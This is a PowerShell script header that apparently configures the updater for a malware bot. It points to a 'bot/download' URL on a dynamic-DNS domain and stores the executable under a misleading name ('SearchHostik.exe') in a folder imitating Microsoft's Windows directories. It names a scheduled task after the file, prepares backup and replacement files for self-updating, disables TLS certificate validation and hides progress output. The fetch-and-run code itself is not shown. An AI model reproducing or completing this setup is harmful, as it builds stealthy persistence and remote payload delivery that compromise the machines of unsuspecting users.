# === 3 BASE CONSTANTS (EDIT ONLY HERE ON MIGRATION) ===
$script:DOWNLOAD_URL = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$script:OLD_EXE      = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'
$script:CURRENT_EXE  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'

# === DERIVED (do not touch) ===
$script:OLD_PROC_NAME     = [System.IO.Path]::GetFileNameWithoutExtension($script:OLD_EXE)
$script:CURRENT_PROC_NAME = [System.IO.Path]::GetFileNameWithoutExtension($script:CURRENT_EXE)
$script:CURRENT_TASK_NAME = $script:CURRENT_PROC_NAME
$script:CURRENT_DIR       = Split-Path -Parent $script:CURRENT_EXE
$script:NEW_FILE          = "$($script:CURRENT_EXE).new"
$script:BACKUP_FILE       = "$($script:CURRENT_EXE).old"
$script:UPD_LOG           = Join-Path $script:CURRENT_DIR 'update_log.txt'
$script:IS_MIGRATION      = -not [string]::Equals($script:OLD_EXE, $script:CURRENT_EXE, 'OrdinalIgnoreCase')

# === NETWORK SETTINGS ===
[Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$global:ProgressPreference = 'SilentlyContinue'